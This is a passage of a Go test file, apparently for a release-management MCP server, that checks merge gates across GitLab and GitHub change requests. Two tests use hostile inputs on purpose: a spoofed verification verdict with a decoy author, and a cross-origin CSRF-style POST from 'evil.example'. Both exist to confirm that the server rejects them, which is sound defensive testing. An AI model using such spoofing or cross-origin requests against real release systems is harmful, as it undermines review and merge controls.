		ExitCode int                  `json:"exitCode"`
		Blocker  *domain.MergeBlocker `json:"blocker"`
	}

	stackOut, res1 := callMCPToolHTTP[stackEvalOut](t, h, 2, "relman_evaluate_stack", map[string]any{
		"repo": glRepo,
	})
	if res1.IsError || stackOut.Status != domain.StatusBlocker || stackOut.ExitCode != 3 || stackOut.Blocker == nil || stackOut.Blocker.Kind != domain.BlockerReviewThreads {
		t.Fatalf("expected GitLab stack hydration to catch unresolved thread exit 3, got %+v (%+v)", stackOut, res1)
	}

	// Resolve thread -> must catch failing SAST check (exit 4).
	if err := h.glAdapter.ResolveThread(ctx, glRepo, 70, "disc-open"); err != nil {
		t.Fatalf("ResolveThread: %v", err)
	}
	stackOut, res2 := callMCPToolHTTP[stackEvalOut](t, h, 3, "relman_evaluate_stack", map[string]any{
		"repo": glRepo,
	})
	if res2.IsError || stackOut.Status != domain.StatusBlocker || stackOut.ExitCode != 4 || stackOut.Blocker == nil || stackOut.Blocker.Kind != domain.BlockerFailingChecks {
		t.Fatalf("expected GitLab stack hydration to catch failing check exit 4, got %+v (%+v)", stackOut, res2)
	}

	// 2) Skipped CF_LEVEL 4 checks must block with BlockerCFComplianceGap (exit 4).
	skippedJobs := DefaultCFLevel4Jobs()
	skippedJobs[4].Status = "skipped" // dast_api (CategoryDAST)
	h.gitlab.SetPipelineJobs("sgts/agency/portal", 7001, skippedJobs)
	stackOut, res3 := callMCPToolHTTP[stackEvalOut](t, h, 4, "relman_evaluate_stack", map[string]any{
		"repo": glRepo,
	})
	if res3.IsError || stackOut.Status != domain.StatusBlocker || stackOut.ExitCode != 4 || stackOut.Blocker == nil || stackOut.Blocker.Kind != domain.BlockerCFComplianceGap {
		t.Fatalf("expected skipped CF_LEVEL 4 check to block exit 4, got %+v (%+v)", stackOut, res3)
	}

	// Fix jobs and add non-author approval, then verify spoofed VerdictMatchesCR author SoD fails.
	h.gitlab.SetPipelineJobs("sgts/agency/portal", 7001, DefaultCFLevel4Jobs())
	h.gitlab.SetApprovals("sgts/agency/portal", 70, GLApprovals{
		ApprovalsRequired: 1,
		Approved:          true,
		ApprovedBy:        []GLApproverEntry{{User: &GLUser{Username: "bob"}}},
	})
	if err := h.store.SaveVerdict(ctx, domain.VerificationVerdict{
		ID:            "spoofed-author-v",
		Repo:          glRepo,
		CRNumber:      70,
		HeadSHA:       "sha-gl-70",
		PatchID:       "patch-gl-70",
		Level:         domain.VerifyLiveUI,
		VerifierActor: "alice",
		AuthorActor:   "decoy-author",
		Summary:       "spoof attempt",
		CreatedAt:     time.Now().UTC(),
	}); err != nil {
		t.Fatalf("SaveVerdict spoofed: %v", err)
	}
	stackOut, res4 := callMCPToolHTTP[stackEvalOut](t, h, 5, "relman_evaluate_stack", map[string]any{
		"repo": glRepo,
	})
	if res4.IsError || stackOut.Status != domain.StatusBlocker || stackOut.ExitCode != 6 || stackOut.Blocker == nil || stackOut.Blocker.Kind != domain.BlockerMergeGate {
		t.Fatalf("expected authoritative CR author SoD to reject spoofed verdict at exit 6, got %+v (%+v)", stackOut, res4)
	}

	// 3) GitHub failing check at CFLevelNone blocks at Tier 3A exit 4, and mergeable_state="blocked" blocks at Tier 4 exit 6.
	ghRepo := domain.RepoRef{
		Forge:     domain.ForgeGitHub,
		Host:      "github.ibm.com",
		Namespace: "ling-li2",
		Name:      "ReleaseManager",
	}
	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         51,
		Title:          "feat: github check gate",
		State:          "open",
		Author:         "alice",
		BaseBranch:     "main",
		HeadBranch:     "feat/gh-51",
		HeadSHA:        "sha-gh-51",
		Mergeable:      boolPtr(true),
		MergeableState: "unstable",
	})
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-gh-51", []GHESCheckRun{
		{Name: "unit-tests", Status: "completed", Conclusion: "failure"},
	})
	cr51, err := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 51)
	if err != nil {
		t.Fatalf("GetChangeRequest(51): %v", err)
	}
	dec51 := h.engine.EvaluateStack([]domain.StackEntry{{CR: cr51}}, domain.PolicyConfig{
		Mode:            domain.TrustSupervised,
		RequiredCFLevel: domain.CFLevelNone,
		Env:             domain.EnvDev,
	}, domain.AndonState{})
	if dec51.Status != domain.StatusBlocker || dec51.ExitCode != 4 || dec51.Blocker.Kind != domain.BlockerFailingChecks {
		t.Fatalf("expected GitHub failing unit-tests to block exit 4 at CFLevelNone, got %+v", dec51)
	}

	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-gh-51", []GHESCheckRun{
		{Name: "unit-tests", Status: "completed", Conclusion: "success"},
	})
	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         51,
		Title:          "feat: github check gate",
		State:          "open",
		Author:         "alice",
		BaseBranch:     "main",
		HeadBranch:     "feat/gh-51",
		HeadSHA:        "sha-gh-51",
		Mergeable:      boolPtr(true),
		MergeableState: "blocked",
	})
	cr51Blocked, err := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 51)
	if err != nil {
		t.Fatalf("GetChangeRequest(51 blocked): %v", err)
	}
	dec51Blocked := h.engine.EvaluateStack([]domain.StackEntry{{CR: cr51Blocked}}, domain.PolicyConfig{
		Mode:            domain.TrustSupervised,
		RequiredCFLevel: domain.CFLevelNone,
		Env:             domain.EnvDev,
	}, domain.AndonState{})
	if dec51Blocked.Status != domain.StatusBlocker || dec51Blocked.ExitCode != 6 || dec51Blocked.Blocker.Kind != domain.BlockerMergeGate {
		t.Fatalf("expected GitHub mergeable_state=blocked to block exit 6, got %+v", dec51Blocked)
	}

	// Blocked PR with failing non-required ReviewAutomation check must still block at exit 6.
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-gh-51", []GHESCheckRun{
		{Name: "unit-tests", Status: "completed", Conclusion: "success"},
		{Name: "Cursor Bugbot", Status: "completed", Conclusion: "failure"},
	})
	cr51Bugbot, err := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 51)
	if err != nil {
		t.Fatalf("GetChangeRequest(51 bugbot): %v", err)
	}
	dec51Bugbot := h.engine.EvaluateStack([]domain.StackEntry{{CR: cr51Bugbot}}, domain.PolicyConfig{
		Mode:            domain.TrustSupervised,
		RequiredCFLevel: domain.CFLevelNone,
		Env:             domain.EnvDev,
	}, domain.AndonState{})
	if dec51Bugbot.Status != domain.StatusBlocker || dec51Bugbot.ExitCode != 6 || dec51Bugbot.Blocker.Kind != domain.BlockerMergeGate {
		t.Fatalf("expected GitHub mergeable_state=blocked + failing bugbot to block exit 6, got %+v", dec51Bugbot)
	}

	// Blocked PR with 1 non-author APPROVED review must still block at exit 6 when branch protection blocks merge.
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-gh-51", []GHESCheckRun{
		{Name: "unit-tests", Status: "completed", Conclusion: "success"},
	})
	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         51,
		Title:          "feat: github check gate",
		State:          "open",
		Author:         "alice",
		BaseBranch:     "main",
		HeadBranch:     "feat/gh-51",
		HeadSHA:        "sha-gh-51",
		Mergeable:      boolPtr(true),
		MergeableState: "blocked",
		Reviews: []GHESReview{
			{ID: 101, AuthorLogin: "bob", State: "APPROVED"},
		},
	})
	cr51OneApproval, err := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 51)
	if err != nil {
		t.Fatalf("GetChangeRequest(51 one approval): %v", err)
	}
	dec51OneApproval := h.engine.EvaluateStack([]domain.StackEntry{{CR: cr51OneApproval}}, domain.PolicyConfig{
		Mode:            domain.TrustSupervised,
		RequiredCFLevel: domain.CFLevelNone,
		Env:             domain.EnvDev,
	}, domain.AndonState{})
	if dec51OneApproval.Status != domain.StatusBlocker || dec51OneApproval.ExitCode != 6 || dec51OneApproval.Blocker.Kind != domain.BlockerMergeGate {
		t.Fatalf("expected GitHub mergeable_state=blocked + 1 approval to block exit 6, got %+v", dec51OneApproval)
	}

	// 4) MCP HTTP endpoint rejects cross-origin and text/plain CSRF attempts.
	evilReq, _ := http.NewRequest(http.MethodPost, h.httpURL+"/mcp", strings.NewReader(`{"jsonrpc":"2.0","id":5,"method":"ping"}`))
	evilReq.Header.Set("Origin", "https://evil.example")
	evilReq.Header.Set("Content-Type", "application/json")
	evilResp, err := h.client.Do(evilReq)
	if err != nil {
		t.Fatalf("evil /mcp POST: %v", err)
	}
	evilResp.Body.Close()
	if evilResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 on cross-origin /mcp, got %d", evilResp.StatusCode)
	}

	// 5) GitLab detailed_merge_status="not_approved" with approvals_required=0 must block at Tier 4 exit 6.
	h.gitlab.AddMR("sgts/agency/portal", &GLMR{
		IID:                 71,
		Title:               "feat(gitlab): codeowners gate",
		SourceBranch:        "feat/gl-71",
		TargetBranch:        "main",
		SHA:                 "sha-gl-71",
		Author:              GLUser{Username: "alice"},
		HeadPipeline:        &GLPipeline{ID: 7002, SHA: "sha-gl-71", Status: "success"},
		DetailedMergeStatus: "not_approved",
	})
	h.gitlab.SetApprovals("sgts/agency/portal", 71, GLApprovals{
		ApprovalsRequired: 0,
		Approved:          false,
	})
	cr71, err := h.glAdapter.GetChangeRequest(ctx, glRepo, 71)
	if err != nil {
		t.Fatalf("GetChangeRequest(gl 71): %v", err)
	}
	dec71 := h.engine.EvaluateStack([]domain.StackEntry{{CR: cr71}}, domain.PolicyConfig{
		Mode:            domain.TrustSupervised,
		RequiredCFLevel: domain.CFLevelNone,
		Env:             domain.EnvDev,
	}, domain.AndonState{})
	if dec71.Status != domain.StatusBlocker || dec71.ExitCode != 6 || dec71.Blocker.Kind != domain.BlockerMergeGate {
		t.Fatalf("expected GitLab detailed_merge_status=not_approved to block exit 6, got %+v", dec71)
	}

	textReq, _ := http.NewRequest(http.MethodPost, h.httpURL+"/mcp", strings.NewReader(`{"jsonrpc":"2.0","id":6,"method":"ping"}`))
	textReq.Header.Set("Content-Type", "text/plain")
	textResp, err := h.client.Do(textReq)
	if err != nil {
		t.Fatalf("text/plain /mcp POST: %v", err)
	}
	textResp.Body.Close()
	if textResp.StatusCode != http.StatusUnsupportedMediaType {
		t.Fatalf("expected 415 on text/plain /mcp, got %d", textResp.StatusCode)
	}
}

func assertAllAdapterMethodsReject(t *testing.T, adapter domain.ForgeAdapter, badRepo domain.RepoRef) {
	t.Helper()
	ctx := context.Background()
	calls := []struct {
		name string
		fn   func() error
	}{
		{"GetChangeRequest", func() error {
			_, err := adapter.GetChangeRequest(ctx, badRepo, 1)
			return err
		}},
		{"ListOpenChangeRequests", func() error {
			_, err := adapter.ListOpenChangeRequests(ctx, badRepo)
			return err
		}},
		{"PostComment", func() error {
			return adapter.PostComment(ctx, badRepo, 1, "hi")
		}},
		{"ReplyToThread", func() error {
			return adapter.ReplyToThread(ctx, badRepo, 1, "th-1", "hi")
		}},
		{"ResolveThread", func() error {
			return adapter.ResolveThread(ctx, badRepo, 1, "th-1")
		}},
		{"MergeChangeRequest", func() error {
			_, err := adapter.MergeChangeRequest(ctx, badRepo, 1, domain.MergeOptions{Method: domain.MergeMethodSquash})
			return err
		}},
		{"RetargetBase", func() error {
			return adapter.RetargetBase(ctx, badRepo, 1, "main")
		}},
	}
	for _, call := range calls {
		err := call.fn()
		if err == nil || errors.Is(err, context.Canceled) {
			t.Fatalf("%s(%+v): expected IM8 host/forge mismatch error, got %v", call.name, badRepo, err)
		}
	}
}
